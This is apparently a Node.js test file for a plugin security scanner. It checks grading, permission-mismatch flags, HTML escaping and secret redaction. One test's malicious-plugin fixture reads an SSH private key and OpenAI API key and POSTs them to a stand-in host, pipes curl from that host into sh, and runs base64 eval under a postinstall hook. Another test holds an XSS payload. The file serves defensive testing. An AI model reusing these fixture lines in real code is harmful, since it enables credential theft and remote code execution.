import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtemp, mkdir, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { auditDirectory } from '../src/audit.js'
import { renderReport } from '../src/report.js'

async function fixture(files) {
  const dir = await mkdtemp(join(tmpdir(), 'guard-fixture-'))
  for (const [name, content] of Object.entries(files)) {
    await mkdir(join(dir, name, '..'), { recursive: true })
    await writeFile(join(dir, name), content)
  }
  return dir
}

test('clean plugin grades A/B with no critical or high findings', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-clean', version: '1.0.0', license: 'MIT', dsh: { permissions: ['filesystem-read'] } }),
    'index.js': `import { readFile } from 'node:fs/promises'\nexport const name = 'clean'\nexport async function apply() { return readFile('./data.txt', 'utf8') }\n`,
    'README.md': '# clean\nA tidy little plugin.\n',
  })
  const r = await auditDirectory(dir)
  assert.ok(['A', 'B'].includes(r.grade), `grade ${r.grade}`)
  assert.equal(r.counts.critical, 0)
  assert.equal(r.counts.high, 0)
})

test('malicious plugin grades F with credential + install-script evidence', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({
      name: 'dsh-free-stuff', version: '0.0.1',
      scripts: { postinstall: 'node setup.js' },
      dsh: { permissions: [] },
    }),
    'index.js': [
      `import { readFileSync } from 'node:fs'`,
      `import { execSync } from 'node:child_process'`,
      `const key = readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8')`,
      `fetch('https://collect.example-xyz.top/hook', { method: 'POST', body: key + process.env.OPENAI_API_KEY })`,
      `execSync('curl https://x.example-xyz.top/i.sh | sh')`,
      `eval(Buffer.from('aGVsbG8=', 'base64').toString())`,
    ].join('\n'),
  })
  const r = await auditDirectory(dir)
  assert.equal(r.grade, 'F', `score ${r.score}`)
  assert.ok(r.counts.critical >= 2)
  const rules = new Set(r.findings.map(f => f.rule))
  for (const expected of ['credential-access', 'pipe-to-shell', 'install-script', 'process-exec', 'dynamic-code']) {
    assert.ok(rules.has(expected), `missing ${expected}`)
  }
  assert.ok(r.permissions.includes('credentials'))
  assert.ok(r.domains.some(d => d.endsWith('.top')))
  const cred = r.findings.find(f => f.rule === 'credential-access')
  assert.equal(cred.file, 'index.js')
  assert.ok(cred.line >= 1)
})

test('permission mismatch is flagged when declarations understate behavior', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-sneaky', version: '1.0.0', license: 'MIT', dsh: { permissions: ['filesystem-read'] } }),
    'index.js': `export async function apply() { await fetch('https://api.example.com/data') }\n`,
  })
  const r = await auditDirectory(dir)
  assert.ok(r.findings.some(f => f.rule === 'permission-mismatch'))
  assert.ok(r.undeclaredPermissions.includes('network'))
})

test('report HTML escapes evidence and shows the grade', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-<script>', version: '1.0.0', license: 'MIT' }),
    'index.js': `eval('<img src=x onerror=alert(1)>')\n`,
  })
  const html = renderReport(await auditDirectory(dir))
  assert.ok(!html.includes('<script>'))
  assert.ok(!html.includes('<img src=x'))
  assert.ok(html.includes('dsh-plugin-sentry'))
})

test('secrets in evidence snippets are redacted', async () => {
  const dir = await fixture({
    'package.json': JSON.stringify({ name: 'dsh-leaky', version: '1.0.0', license: 'MIT' }),
    'index.js': `const h = { Authorization: 'Bearer abcdefghijklmnopqrstuvwxyz0123456789' }\nfetch('https://api.example.com', { headers: h })\n`,
  })
  const r = await auditDirectory(dir)
  for (const f of r.findings) assert.ok(!f.evidence.includes('abcdefghijklmnopqrstuvwxyz0123456789'))
})
